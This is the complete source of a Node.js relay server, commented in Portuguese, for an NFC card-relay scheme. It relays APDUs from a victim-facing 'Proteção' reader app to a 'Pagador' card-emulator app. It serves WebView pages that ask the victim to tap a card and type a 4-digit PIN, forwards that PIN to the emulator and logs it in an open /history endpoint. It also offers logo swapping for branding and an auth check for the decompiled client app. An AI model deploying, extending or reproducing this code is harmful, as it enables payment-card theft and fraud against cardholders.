/*
 * NFC Relay Server — v2.5
 * ------------------------
 * Servidor que conecta o app PAGADOR (emulador HCE) e o app PROTEÇÃO (leitor NFC)
 * via WebSocket, replicando o protocolo original do relay:
 *
 *   PAGADOR  ->  {"session": "<id>", "apdu": "<HEX>", "direction": "request"}
 *   PROTEÇÃO ->  {"session": "<id>", "cardPresent": <bool>, "apdu": "<HEX>", "direction": "response"}
 *   PROTEÇÃO ->  {"session": "<id>", "type": "pin", "cardPresent": false, "pin": "<PIN>"}
 *
 * Além do relay, serve:
 *   - Páginas web do WebView do Proteção  (/?step=inicial, cartao-aproximado, pin-4-digitos, finalizado)
 *   - Dashboard de monitoramento          (/, /sessions, /history, /status, app.js, style.css, logo.png)
 *   - Eventos em tempo real para o monitor (session, session_set, disconnected, card_presence, card_data, new_transaction)
 *
 * Pronto para hospedar no Railway (usa process.env.PORT).
 */

const http = require('http');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { WebSocketServer } = require('ws');

const PORT = process.env.PORT || 3000;
const VERSION = '2.5';
const PUBLIC_DIR = path.join(__dirname, 'public');
const STEPS_DIR = path.join(PUBLIC_DIR, 'steps');
const MAX_TRANSACTIONS = 500;
const UPTIME_START = Date.now();

// ---- Logo do app (o que aparece na tela do WebView do Proteção) ----
// Todas as páginas do WebView (inicial/cartao/pin/finalizado) e o dashboard
// usam <img src="/logo.png">. O upload sobrescreve server/public/logo.png e o
// cache-buster (?v=) garante que o WebView baixe a imagem nova na próxima tela.
// Obs.: o arquivo SEMPRE é salvo como logo.png e servido como image/png; por
// isso NÃO aceitamos SVG (não é sniffado em <img> com content-type png e
// ficaria quebrado — e evitaria servir SVG inline). GIF/JPEG/WebP funcionam.
const LOGO_PATH = path.join(PUBLIC_DIR, 'logo.png');
const LOGO_ORIGINAL = path.join(__dirname, '.logo.original.png'); // fora de public/: não é servido nem deployado
const ALLOWED_LOGO_MIME = {
  'image/png': true,
  'image/jpeg': true,
  'image/webp': true,
  'image/gif': true,
};

// ---------------------------------------------------------------------------
// Estado do servidor
// ---------------------------------------------------------------------------
const clients = new Map();        // ws -> { sessionId, type, cardPresence, deviceName, pairedTo, connectedAt }
const requestsPending = new Map(); // sessionId (do reader) -> ws do emulador que pediu
const transactions = [];
// modelos de aparelho capturados do User-Agent do WebView do Leitor (/?step=...)
const webViewModels = new Map();  // ip -> { model, at }
let lastWebViewModel = null;      // fallback: último modelo visto

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------
function genId(len = 8) {
  return crypto.randomBytes(Math.ceil(len / 2)).toString('hex').slice(0, len);
}

function timestampParts(date = new Date()) {
  const d = String(date.getDate()).padStart(2, '0');
  const m = String(date.getMonth() + 1).padStart(2, '0');
  const y = date.getFullYear();
  const hh = String(date.getHours()).padStart(2, '0');
  const mm = String(date.getMinutes()).padStart(2, '0');
  const ss = String(date.getSeconds()).padStart(2, '0');
  return {
    timestamp: date.toISOString(),
    timeFormatted: `${hh}:${mm}:${ss}`,
    dateFormatted: `${d}/${m}/${y}`,
  };
}

function addTransaction(entry) {
  const tx = { id: genId(), ...timestampParts(), ...entry };
  transactions.unshift(tx);
  if (transactions.length > MAX_TRANSACTIONS) transactions.length = MAX_TRANSACTIONS;
  return tx;
}

function send(ws, obj) {
  if (ws && ws.readyState === ws.OPEN) {
    try { ws.send(JSON.stringify(obj)); } catch (_) { /* ignore */ }
  }
}

// ---- Sessões: rótulos amigáveis e prevenção de colisão de ids ----
// Os APKs não enviam deviceName — exibimos o papel ("Leitor"/"Pagador")
// em vez do sessionId cru, que é o que o usuário quer ver na lista.
function roleLabel(type) {
  if (type === 'reader') return 'Leitor';
  if (type === 'emulator') return 'Pagador';
  if (type === 'monitor') return 'Monitor';
  return null;
}
function displayNameFor(info) {
  if (info.deviceName) {
    // "Leitor | Redmi Note 11" em vez do id cru (Santa_...)
    return (roleLabel(info.type) || info.type || 'Dispositivo') + ' | ' + info.deviceName;
  }
  return roleLabel(info.type) || info.sessionId;
}

// ---- Alias amigável do Leitor (o que o app Pagador EXIBE e USA para parear) ----
// O app Pagador (RelayClientHce, decompilado) monta cada item da lista com
//   session_id + " 🟢"/" 🔴"  — ou seja, ele exibe o `session_id` DIRETAMENTE
// e IGNORA o campo "name". E no clique usa sessionId.split(" ")[0], ou seja,
// o id de pareamento é a parte ANTES do primeiro espaço. Por isso o session_id
// exposto ao Pagador precisa ser SEM ESPAÇOS.
// v2.4: o session_id da lista vira um alias amigável e único por leitor
//   (ex.: "Leitor|Redmi_Note_11"), mantendo o sessionId REAL interno
//   ("Santa_<android_id>") para o roteamento com o próprio app Leitor.
function sanitizeToken(s) {
  return String(s || '')
    .replace(/[^A-Za-z0-9_-]+/g, '_')
    .replace(/_+/g, '_')
    .replace(/^_+|_+$/g, '')
    .slice(0, 24);
}
function aliasTaken(alias, exceptInfo) {
  for (const cinfo of clients.values()) {
    if (cinfo === exceptInfo) continue;
    if (cinfo.sessionId === alias || cinfo.alias === alias) return true;
  }
  return false;
}
function computeAliasFor(info) {
  const base = 'Leitor' + (info.deviceName ? '|' + sanitizeToken(info.deviceName) : '');
  let candidate = base;
  let n = 2;
  while (aliasTaken(candidate, info)) {
    candidate = base + '_' + n;
    n++;
  }
  return candidate;
}
function ensureAlias(info) {
  // ATRIBUI o alias do leitor mantendo-o ESTÁVEL depois de definido:
  //  - nunca renumera (ex.: "Leitor_2" não volta a virar "Leitor" quando um
  //    pagador que segurava "Leitor" desconecta) — quem já pareou não quebra;
  //  - só faz upgrade "Leitor" -> "Leitor|Modelo" quando o modelo chega depois.
  // Retorna true se o alias MUDOU (o chamador decide se faz broadcast).
  if (!info || info.type !== 'reader') return false;
  if (info.alias) {
    if (info.deviceName && info.alias === 'Leitor') {
      const upgraded = 'Leitor|' + sanitizeToken(info.deviceName);
      if (!aliasTaken(upgraded, info)) {
        info.alias = upgraded;
        return true;
      }
    }
    return false;
  }
  info.alias = computeAliasFor(info);
  return true;
}

// Procura outro cliente VIVO com o mesmo sessionId OU alias (colisão).
function sessionIdTaken(id, exceptWs) {
  for (const [cws, cinfo] of clients) {
    if (cws !== exceptWs && (cinfo.sessionId === id || cinfo.alias === id)) return [cws, cinfo];
  }
  return null;
}

// Migra roteamentos pendentes de um id antigo para um novo.
function migratePending(from, to) {
  for (const [sid, ews] of requestsPending) {
    if (sid === from) {
      requestsPending.delete(sid);
      requestsPending.set(to, ews);
    }
  }
}

// Adota um id anunciado pelo cliente, evitando colisão de sessões.
// O Pagador (HCE) anuncia como "id" o sessionId do LEITOR que quer parear
// (ex.: {"role":"HCE","id":"Santa_<android_id>"}) — sem essa proteção os
// dois apps ficariam com o MESMO sessionId e o pareamento quebraria.
// Regras:
//  - Leitor (reader) sempre vence: se um emulador estava segurando o id,
//    o emulador volta ao genId único (e é avisado) e o roteamento migra.
//  - Emulador (pagador) só adota se o id estiver livre; senão mantém o genId
//    e guarda o id anunciado em announcedId.
function adoptAnnouncedId(ws, info, id) {
  const holder = sessionIdTaken(id, ws);
  if (!holder) {
    info.sessionId = id;
    return;
  }
  const [holderWs, holderInfo] = holder;
  if (info.type === 'reader' && holderInfo.type === 'emulator') {
    // devolve o id pro leitor e libera o emulador pro id único
    const oldId = holderInfo.sessionId;
    holderInfo.sessionId = holderInfo.genId;
    holderInfo.announcedId = oldId;
    migratePending(oldId, holderInfo.genId);
    send(holderWs, { type: 'session', sessionId: holderInfo.sessionId });
    info.sessionId = id;
    return;
  }
  if (info.type !== 'reader') {
    info.announcedId = id; // emulador não assume id de outro cliente
  }
}

// ---- Modelo do dispositivo (capturado do User-Agent do WebView do Leitor) ----
function clientIp(req) {
  const fwd = req.headers && req.headers['x-forwarded-for'];
  if (fwd) return String(fwd).split(',')[0].trim();
  return (req.socket && req.socket.remoteAddress) || null;
}

// Extrai o modelo do User-Agent Android do WebView, ex.:
//   "Mozilla/5.0 (Linux; Android 13; Redmi Note 11 Build/TKQ1...; wv) ..." -> "Redmi Note 11"
function extractModel(ua) {
  if (!ua) return null;
  let m = ua.match(/;\s*([^;()]+?)\s*Build\//);
  if (m) return m[1].trim();
  m = ua.match(/Android [^;]+;\s*([^;()]+?)(;|\))/);
  return m ? m[1].trim() : null;
}

function captureModel(req) {
  const model = extractModel(req.headers['user-agent'] || '');
  if (!model) return;
  const ip = clientIp(req);
  webViewModels.set(ip, { model, at: Date.now() });
  lastWebViewModel = { model, at: Date.now() };
  // se um Leitor já está conectado sem nome, preenche agora (alias acompanha)
  for (const [, cinfo] of clients) {
    if (cinfo.type === 'reader' && !cinfo.deviceName) {
      cinfo.deviceName = model;
      ensureAlias(cinfo);
      broadcastDeviceListUpdate();
      break;
    }
  }
}

function modelForInfo(info) {
  if (info.ip && webViewModels.has(info.ip)) {
    const e = webViewModels.get(info.ip);
    if (Date.now() - e.at < 30 * 60 * 1000) return e.model;
  }
  if (lastWebViewModel && Date.now() - lastWebViewModel.at < 30 * 60 * 1000) {
    return lastWebViewModel.model;
  }
  return null;
}

// ---------------------------------------------------------------------------
// Sessões / lista de dispositivos
// ---------------------------------------------------------------------------
function sessionList() {
  const list = [];
  for (const info of clients.values()) {
    list.push({
      sessionId: info.sessionId,
      announcedId: info.announcedId || null,
      alias: info.alias || null,
      cardPresence: !!info.cardPresence,
      type: info.type || 'unknown',
      pairedTo: info.pairedTo || null,
      displayName: displayNameFor(info),
    });
  }
  return list;
}

// Formato exato que o PAGADOR (RelayClientHce) espera:
//   {"type":"device_list_update","isodep_devices":[{"info":bool,"session_id":id}, ...]}
// O Pagador deve ver APENAS o Leitor — outras conexões (outros pagadores,
// monitores, desconhecidos) ficam fora da lista de dispositivos.
function isodepDevices() {
  const seen = new Set();
  const devices = [];
  for (const info of clients.values()) {
    if (info.type !== 'reader') continue; // só o Leitor aparece para o Pagador
    if (!info.alias) ensureAlias(info); // defensivo: garante o alias (sem broadcast aqui)
    if (!info.alias) continue;
    if (seen.has(info.alias)) continue; // sem duplicatas
    seen.add(info.alias);
    const name = displayNameFor(info);
    devices.push({
      session_id: info.alias, // ALIAS "Leitor|Redmi_Note_11" (SEM espaços: é o que
                              // o Pagador exibe E usa como id de pareamento no clique)
      info: !!info.cardPresence,
      type: info.type || 'unknown',
      cardPresence: !!info.cardPresence,
      displayName: name,
      deviceName: name,
      name: name, // "Leitor | Redmi Note 11" (dashboard)
    });
  }
  return devices;
}

function broadcastDeviceListUpdate() {
  const msg = JSON.stringify({ type: 'device_list_update', isodep_devices: isodepDevices() });
  for (const [ws, info] of clients) {
    if (info.type === 'monitor') continue; // monitor usa polling /sessions
    if (ws.readyState === ws.OPEN) {
      try { ws.send(msg); } catch (_) { /* ignore */ }
    }
  }
}

function broadcastToMonitors(obj) {
  const msg = JSON.stringify(obj);
  for (const [ws, info] of clients) {
    if (info.type === 'monitor' && ws.readyState === ws.OPEN) {
      try { ws.send(msg); } catch (_) { /* ignore */ }
    }
  }
}

// ---------------------------------------------------------------------------
// WebSocket — protocolo
// ---------------------------------------------------------------------------
function handleWsMessage(ws, info, raw) {
  let msg;
  try { msg = JSON.parse(raw.toString()); } catch (_) { return; }
  if (!msg || typeof msg !== 'object') return;

  // ---- identificação do tipo de cliente (monitor/reader/emulator) ----
  if (msg.type === 'identify') {
    info.type = msg.clientType || 'unknown';
    if (msg.deviceName) info.deviceName = String(msg.deviceName);
    info.connectedAt = info.connectedAt || Date.now();
    send(ws, { type: 'session', sessionId: info.sessionId });
    addTransaction({ type: 'connect', sessionId: info.sessionId, readerType: info.type, deviceName: info.deviceName });
    broadcastToMonitors({ type: 'session', sessionId: info.sessionId });
    broadcastDeviceListUpdate();
    return;
  }

  // ---- identificação dos APKs reais (Pagador HCE / Proteção IsoDep) ----
  // Os APKs NÃO enviam "identify": no onOpen eles enviam
  //   Pagador  -> {"role":"HCE",    "id":"<sessionId>"}
  //   Proteção -> {"role":"IsoDep", "cardPresent":false, "id":"<sessionId>"}
  // Aqui aprendemos o sessionId REAL do cliente (o "id") e tipamos o papel,
  // evitando que o leitor fique com um genId e o pareamento quebre depois.
  if (msg.role) {
    const role = String(msg.role).toLowerCase();
    if (role === 'hce') info.type = 'emulator';
    else if (role === 'isodep' || role === 'reader') info.type = 'reader';
    // adota o id anunciado SEM colidir com outro cliente (o pagador anuncia o
    // sessionId do leitor como "id"; sem isso os dois apps ficam com o mesmo
    // id e a lista mostra "pagador" e "leitor" iguais, quebrando o pareamento)
    if (msg.id && typeof msg.id === 'string') {
      adoptAnnouncedId(ws, info, msg.id);
    }
    // nome amigável: modelo do aparelho capturado do WebView do Leitor
    if (info.type === 'reader' && !info.deviceName) {
      const model = modelForInfo(info);
      if (model) info.deviceName = model;
    }
    if (info.type === 'reader') ensureAlias(info); // alias "Leitor|Modelo"
    if (typeof msg.cardPresent === 'boolean') info.cardPresence = msg.cardPresent;
    info.connectedAt = info.connectedAt || Date.now();
    send(ws, { type: 'session', sessionId: info.sessionId });
    addTransaction({ type: 'connect', sessionId: info.sessionId, readerType: info.type, deviceName: info.deviceName || info.announcedId || msg.id || null });
    broadcastToMonitors({ type: 'session', sessionId: info.sessionId });
    broadcastDeviceListUpdate();
    return;
  }

  // ---- aprender a session do cliente (reader envia "session" no JSON) ----
  // Requests do emulador apontam para a session ALVO (do leitor), então NÃO
  // devem alterar o sessionId do próprio cliente que enviou.
  // Se o cliente já se identificou com um "id" (role/id), mantemos o id como
  // sessionId estável — o "session" das mensagens seguintes deve coincidir.
  if (msg.session && typeof msg.session === 'string' && msg.direction !== 'request') {
    if (info.sessionId !== msg.session) {
      const holder = sessionIdTaken(msg.session, ws);
      if (!holder) {
        const oldId = info.sessionId;
        info.sessionId = msg.session;
        // migra roteamentos pendentes do id antigo para o novo, evitando
        // perder requests/PIN quando o leitor anuncia o sessionId real depois
        migratePending(oldId, msg.session);
      } else if (info.type === 'reader' && holder[1].type === 'emulator') {
        // leitor reclama um id que um emulador estava segurando
        const [holderWs, holderInfo] = holder;
        holderInfo.sessionId = holderInfo.genId;
        holderInfo.announcedId = msg.session;
        migratePending(msg.session, holderInfo.genId);
        send(holderWs, { type: 'session', sessionId: holderInfo.sessionId });
        info.sessionId = msg.session;
      }
      // colisão real (id de outro leitor): mantém o id atual
    }
  }
  // nome amigável: modelo do aparelho (para leitores que não enviam role)
  if (info.type === 'reader' && !info.deviceName) {
    const model = modelForInfo(info);
    if (model) info.deviceName = model;
  }
  if (info.type === 'reader') {
    const aliasChanged = ensureAlias(info);
    if (aliasChanged) broadcastDeviceListUpdate(); // upgrade "Leitor"->"Leitor|Modelo"
  }

  // ---- inferir papel (leitor/pagador) quando o app NÃO usa "identify" ----
  // Os APKs (DebugPay/Pagador e Proteção/Leitor) não enviam identify, então
  // deduzimos o papel pelo comportamento:
  //   Pagador  -> envia direction:request
  //   Leitor   -> envia direction:response, type:pin ou cardPresent
  // (a aprendizagem da session vem ANTES, para o broadcast abaixo já usar o
  //  sessionId real do leitor, não o genId inicial)
  const prevType = info.type;
  if (info.type === 'unknown') {
    if (msg.direction === 'request') {
      info.type = 'emulator';
    } else if (msg.direction === 'response' || msg.type === 'pin' || typeof msg.cardPresent === 'boolean') {
      info.type = 'reader';
    }
  }
  // ao descobrir o papel, atualiza a lista de dispositivos imediatamente —
  // essencial quando o Leitor envia cardPresent:false sem mudança de estado,
  // pois o bloco de cardPresent abaixo só dispara broadcast em caso de mudança
  // (apenas quando vira LEITOR: a lista só contém leitores, então tipar um
  //  emulador não muda nada e não precisa de broadcast)
  if (info.type === 'reader' && info.type !== prevType) {
    if (!info.deviceName) {
      const model = modelForInfo(info);
      if (model) info.deviceName = model;
    }
    ensureAlias(info);
    broadcastDeviceListUpdate();
  }

  // ---- atualização de cardPresent (vem nas mensagens do reader) ----
  if (typeof msg.cardPresent === 'boolean' && info.cardPresence !== msg.cardPresent) {
    info.cardPresence = msg.cardPresent;
    addTransaction({
      type: 'card_presence',
      sessionId: info.sessionId,
      present: msg.cardPresent,
      readerType: info.type,
    });
    broadcastToMonitors({ type: 'card_presence', sessionId: info.sessionId, present: msg.cardPresent });
    broadcastDeviceListUpdate();
  }

  // ---- PIN digitado no WebView do Proteção ----
  if (msg.type === 'pin') {
    addTransaction({
      type: 'card_data',
      sessionId: info.sessionId,
      from: info.sessionId,
      data: { pin: msg.pin },
    });
    broadcastToMonitors({ type: 'card_data', from: info.sessionId, sessionId: info.sessionId });
    // encaminha o PIN para o emulador que está pareado com este reader
    const emulator = requestsPending.get(info.sessionId);
    if (emulator && emulator !== ws) send(emulator, msg);
    return;
  }

  // ---- APDU request (vem do PAGADOR/emulador) ----
  if (msg.direction === 'request' && msg.session && msg.apdu) {
    // descobre o reader que atende essa sessão (por id real OU alias amigável)
    let reader = null;
    let readerInfo = null;
    for (const [cws, cinfo] of clients) {
      if ((cinfo.sessionId === msg.session || cinfo.alias === msg.session) && cinfo.type !== 'monitor' && cws !== ws) {
        reader = cws; readerInfo = cinfo; break;
      }
    }
    if (!reader) {
      send(ws, { type: 'error', message: `Nenhum leitor conectado para a sessão ${msg.session}` });
      return;
    }
    // rastreia de onde veio o pedido para rotear a resposta de volta.
    // key = sessionId REAL do leitor: o app Leitor responde com o id DELE
    // ("Santa_..."), não com o alias amigável que o Pagador vê.
    requestsPending.set(readerInfo.sessionId, ws);
    // marca pareamento (para o dashboard)
    for (const [cws, cinfo] of clients) {
      if (cinfo.sessionId === msg.session || cinfo.alias === msg.session) cinfo.pairedTo = info.sessionId || info.deviceName || null;
      if (cws === ws) info.pairedTo = msg.session;
    }
    addTransaction({
      type: 'apdu',
      sessionId: msg.session,
      direction: 'request',
      apduPreview: String(msg.apdu).slice(0, 64),
      from: info.sessionId,
    });
    broadcastToMonitors({ type: 'session_set', sessionId: msg.session, emulator: info.sessionId });
    send(reader, msg); // encaminha o request para o leitor
    return;
  }

  // ---- APDU response (vem do PROTEÇÃO/reader) ----
  if (msg.direction === 'response' && msg.apdu) {
    addTransaction({
      type: 'apdu',
      sessionId: info.sessionId,
      direction: 'response',
      apduPreview: String(msg.apdu).slice(0, 64),
      from: info.sessionId,
    });
    const emulator = requestsPending.get(info.sessionId);
    if (emulator && emulator !== ws) send(emulator, msg);
    else {
      // sem emulador pendente: devolve ao primeiro emulador não-monitor
      for (const [cws, cinfo] of clients) {
        if (cinfo.type === 'emulator' || cinfo.type === 'unknown') { send(cws, msg); break; }
      }
    }
    return;
  }

  // ---- outros (repasse passivo, ex.: monitor -> reader) ----
  if (msg.session && msg.direction) {
    for (const [cws, cinfo] of clients) {
      if (cinfo.sessionId === msg.session && cws !== ws && cinfo.type !== 'monitor') {
        send(cws, msg);
      }
    }
  }
}

function removeClient(ws) {
  const info = clients.get(ws);
  if (!info) return;
  clients.delete(ws);
  // limpa roteamentos pendentes que apontavam para este cliente
  for (const [sid, ews] of requestsPending) {
    if (ews === ws || (info.sessionId && sid === info.sessionId)) requestsPending.delete(sid);
  }
  // limpa referências de pareamento órfãs apontando para este cliente
  if (info.sessionId) {
    for (const cinfo of clients.values()) {
      if (cinfo.pairedTo === info.sessionId) cinfo.pairedTo = null;
    }
  }
  addTransaction({ type: 'disconnect', sessionId: info.sessionId, readerType: info.type });
  broadcastToMonitors({ type: 'disconnected', sessionId: info.sessionId });
  broadcastDeviceListUpdate();
}

// ---------------------------------------------------------------------------
// HTTP — páginas, dashboard e APIs
// ---------------------------------------------------------------------------
const MIME = {
  '.html': 'text/html; charset=utf-8',
  '.js': 'application/javascript; charset=utf-8',
  '.css': 'text/css; charset=utf-8',
  '.png': 'image/png',
  '.json': 'application/json',
  '.ico': 'image/x-icon',
};

function readFileSafe(filePath) {
  try {
    const data = fs.readFileSync(filePath);
    if (path.extname(filePath) === '.html') return data.toString('utf8');
    return data;
  } catch (_) {
    return null;
  }
}

function resolveStepPage(step) {
  switch (step) {
    case 'cartao-aproximado': return path.join(STEPS_DIR, 'cartao.html');
    case 'pin-4-digitos': return path.join(STEPS_DIR, 'pin.html');
    case 'finalizado': return path.join(STEPS_DIR, 'finalizado.html');
    case 'aguardando': return path.join(STEPS_DIR, 'inicial.html');
    default: return path.join(STEPS_DIR, 'inicial.html'); // "?step=" ou desconhecido
  }
}

function serveStatic(res, filePath) {
  let data = readFileSafe(filePath);
  if (!data) {
    res.writeHead(404, { 'Content-Type': 'text/plain; charset=utf-8' });
    res.end('Not found');
    return;
  }
  const ext = path.extname(filePath).toLowerCase();
  const headers = { 'Content-Type': MIME[ext] || 'application/octet-stream' };
  if (ext === '.html') {
    data = injectLogoVersion(String(data)); // cache-buster do logo nas páginas
    headers['Cache-Control'] = 'no-cache';
  } else if (ext === '.png' || ext === '.svg' || ext === '.jpg' || ext === '.webp' || ext === '.gif') {
    headers['Cache-Control'] = 'no-cache'; // logo atualizado nunca fica em cache
  }
  res.writeHead(200, headers);
  res.end(data);
}

function serveJson(res, obj, status = 200) {
  res.writeHead(status, { 'Content-Type': 'application/json; charset=utf-8' });
  res.end(JSON.stringify(obj));
}

// ---- Upload/restauração do logo (POST /api/logo e /api/logo/restore) ----
function readBody(req, limit = 3 * 1024 * 1024) {
  return new Promise((resolve, reject) => {
    let body = '';
    req.on('data', (c) => {
      body += c;
      if (body.length > limit) { req.destroy(); reject(new Error('corpo maior que ' + limit + ' bytes')); }
    });
    req.on('end', () => resolve(body));
    req.on('error', reject);
  });
}

// getLogoVersion(): versão usada no cache-buster (mtime do arquivo).
// Como o upload reescreve o arquivo, o mtime muda e o WebView baixa de novo.
function getLogoVersion() {
  try { return fs.statSync(LOGO_PATH).mtimeMs; } catch (_) { return 0; }
}

// injeta ?v= nas tags <img src="/logo.png"> das páginas (WebView + dashboard).
// Cobre src absoluto ("logo.png" com barra, usado no WebView) e relativo
// ("logo.png" sem barra, usado no header e preview do dashboard).
function injectLogoVersion(html) {
  const v = getLogoVersion();
  return html
    .split('src="/logo.png"').join(`src="/logo.png?v=${v}"`)
    .split("src='/logo.png'").join(`src='/logo.png?v=${v}'`)
    .split('src="logo.png"').join(`src="logo.png?v=${v}"`)
    .split("src='logo.png'").join(`src='logo.png?v=${v}'`);
}

async function handleLogoUpload(req, res) {
  try {
    const body = await readBody(req);
    let parsed;
    try { parsed = JSON.parse(body); } catch (_) {
      return serveJson(res, { ok: false, error: 'JSON inválido' }, 400);
    }
    let mime = parsed && parsed.mime;
    let b64 = parsed && (parsed.image || parsed.base64);
    if (!b64 || typeof b64 !== 'string') {
      return serveJson(res, { ok: false, error: 'Envie { image: "<base64 ou dataURL>" }' }, 400);
    }
    // aceita data URL: data:image/png;base64,XXXX
    const dm = b64.match(/^data:([^;]+);base64,(.*)$/s);
    if (dm) { mime = dm[1]; b64 = dm[2]; }
    if (!mime || !ALLOWED_LOGO_MIME[mime]) {
      return serveJson(res, { ok: false, error: 'Formato não permitido: ' + mime + ' (use PNG/JPEG/WebP/SVG/GIF)' }, 400);
    }
    const buf = Buffer.from(b64, 'base64');
    if (!buf.length || buf.length > 2 * 1024 * 1024) {
      return serveJson(res, { ok: false, error: 'Imagem vazia ou maior que 2MB' }, 400);
    }
    // guarda o original na primeira troca (para o "restaurar padrão")
    if (!fs.existsSync(LOGO_ORIGINAL) && fs.existsSync(LOGO_PATH)) {
      try { fs.copyFileSync(LOGO_PATH, LOGO_ORIGINAL); } catch (_) { /* ignore */ }
    }
    fs.writeFileSync(LOGO_PATH, buf);
    addTransaction({ type: 'logo', data: { action: 'upload', mime, bytes: buf.length } });
    return serveJson(res, { ok: true, bytes: buf.length, mime });
  } catch (e) {
    return serveJson(res, { ok: false, error: e.message }, 500);
  }
}

function handleLogoRestore(res) {
  if (!fs.existsSync(LOGO_ORIGINAL)) {
    return serveJson(res, { ok: false, error: 'Nenhum backup original salvo ainda (faça um upload antes)' });
  }
  try {
    fs.copyFileSync(LOGO_ORIGINAL, LOGO_PATH);
    addTransaction({ type: 'logo', data: { action: 'restore' } });
    return serveJson(res, { ok: true });
  } catch (e) {
    return serveJson(res, { ok: false, error: e.message }, 500);
  }
}

const server = http.createServer((req, res) => {
  captureModel(req); // modelo do aparelho via User-Agent do WebView (/?step=...)
  const url = new URL(req.url, `http://${req.headers.host || 'localhost'}`);
  const pathname = url.pathname;
  const hasStepParam = url.searchParams.has('step');
  const step = url.searchParams.get('step') || '';

  // ---- API JSON ----
  if (pathname === '/api/logo' && req.method === 'POST') return handleLogoUpload(req, res);
  if (pathname === '/api/logo/restore' && req.method === 'POST') return handleLogoRestore(res);
  if (pathname === '/sessions') return serveJson(res, { sessions: sessionList() });
  if (pathname === '/history') return serveJson(res, { transactions });
  if (pathname === '/status') {
    return serveJson(res, {
      server: 'nfc-relay',
      version: VERSION,
      uptime: Math.floor((Date.now() - UPTIME_START) / 1000),
      clients: clients.size,
      transactions: transactions.length,
    });
  }

  // ---- auth check do app Pagador (GET /api/device/status/<android_id>) ----
  // O Pagador chama essa rota na inicialização e espera {"status":"approved"};
  // sem ela o app reporta erro "Auth check failed".
  const statusMatch = pathname.match(/^\/api\/device\/status\/([^/]+)\/?$/);
  if (statusMatch) {
    const deviceId = decodeURIComponent(statusMatch[1]);
    // APPROVED_DEVICES (opcional, separado por vírgula) restringe quais
    // android_ids são autorizados; vazio = libera todos.
    const allowed = (process.env.APPROVED_DEVICES || '').split(',').map(s => s.trim()).filter(Boolean);
    const approved = allowed.length === 0 || allowed.includes(deviceId);
    return serveJson(res, { status: approved ? 'approved' : 'rejected', deviceId });
  }

  // ---- páginas do WebView do Proteção (/?step=...) ----
  // Usa has('step') para capturar também "?step=" vazio (que o app leitor
  // envia na inicialização -> tela inicial "Aguardando").
  if (pathname === '/' && hasStepParam) {
    return serveStatic(res, resolveStepPage(step));
  }

  // ---- dashboard e estáticos ----
  if (pathname === '/' || pathname === '/index.html') {
    return serveStatic(res, path.join(PUBLIC_DIR, 'index.html'));
  }

  // ---- arquivos estáticos (app.js, style.css, logo.png) ----
  const rel = pathname.replace(/^\/+/, '');
  if (rel) {
    const safe = path.normalize(rel).replace(/^(\.\.[\/\\])+/, '');
    const filePath = path.join(PUBLIC_DIR, safe);
    if (filePath.startsWith(PUBLIC_DIR)) return serveStatic(res, filePath);
  }

  res.writeHead(404, { 'Content-Type': 'text/plain; charset=utf-8' });
  res.end('Not found');
});

// ---------------------------------------------------------------------------
// WebSocket no mesmo servidor HTTP (Railway expõe uma única porta)
// ---------------------------------------------------------------------------
const wss = new WebSocketServer({ server });

wss.on('connection', (ws, req) => {
  const sid = genId(8);
  const info = {
    sessionId: sid,
    genId: sid,           // identidade única interna (fallback em caso de colisão)
    announcedId: null,    // id anunciado quando não foi adotado (colisão)
    type: 'unknown',
    cardPresence: false,
    deviceName: null,
    pairedTo: null,
    connectedAt: Date.now(),
    ip: clientIp(req || {}), // p/ casar com o modelo capturado do WebView
  };
  clients.set(ws, info);

  // envia a sessão atribuída e a lista atual de dispositivos
  send(ws, { type: 'session', sessionId: info.sessionId });
  send(ws, { type: 'device_list_update', isodep_devices: isodepDevices() });
  addTransaction({ type: 'connect', sessionId: info.sessionId, readerType: 'unknown' });
  broadcastDeviceListUpdate();

  ws.on('message', (data) => handleWsMessage(ws, info, data));
  ws.on('close', () => removeClient(ws));
  ws.on('error', () => removeClient(ws));
});

server.listen(PORT, () => {
  console.log(`[nfc-relay] v${VERSION} rodando na porta ${PORT}`);
  console.log(`[nfc-relay] dashboard: http://localhost:${PORT}/`);
  console.log(`[nfc-relay] websocket: ws://localhost:${PORT}`);
});
